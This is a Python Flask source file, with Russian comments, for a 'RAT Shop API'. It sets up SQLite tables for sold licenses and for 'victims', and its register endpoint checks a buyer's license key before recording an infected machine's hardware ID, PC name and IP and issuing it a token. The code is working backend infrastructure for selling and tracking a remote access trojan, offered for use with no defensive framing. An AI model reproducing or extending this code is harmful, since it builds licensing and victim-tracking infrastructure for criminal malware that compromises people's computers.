from flask import Flask, request, jsonify
import sqlite3
import uuid
import time
import json

app = Flask(__name__)

# Создаем БД
def init_db():
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS licenses (
        id TEXT PRIMARY KEY,
        buyer_id INTEGER,
        duration TEXT,
        created_at INTEGER,
        expires_at INTEGER,
        status TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        license_id TEXT,
        hardware_id TEXT,
        pc_name TEXT,
        ip TEXT,
        rat_token TEXT,
        status TEXT,
        first_seen INTEGER
    )''')
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def home():
    return 'RAT Shop API работает!'

@app.route('/api/register', methods=['POST'])
def register():
    data = request.json
    license_key = data.get('license_key')
    hardware_id = data.get('hardware_id')
    pc_name = data.get('pc_name')
    ip = data.get('ip')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    
    # Проверяем лицензию
    c.execute("SELECT * FROM licenses WHERE id=? AND status='active' AND expires_at > ?", 
              (license_key, int(time.time())))
    license = c.fetchone()
    
    if not license:
        conn.close()
        return jsonify({'status': 'error', 'message': 'Invalid license'})
    
    # Создаем токен
    rat_token = str(uuid.uuid4()).replace('-', '')[:16]
    
    c.execute("INSERT INTO victims (license_id, hardware_id, pc_name, ip, rat_token, status, first_seen) VALUES (?,?,?,?,?,?,?)",
              (license_key, hardware_id, pc_name, ip, rat_token, 'offline', int(time.time())))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success', 'rat_token': rat_token})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)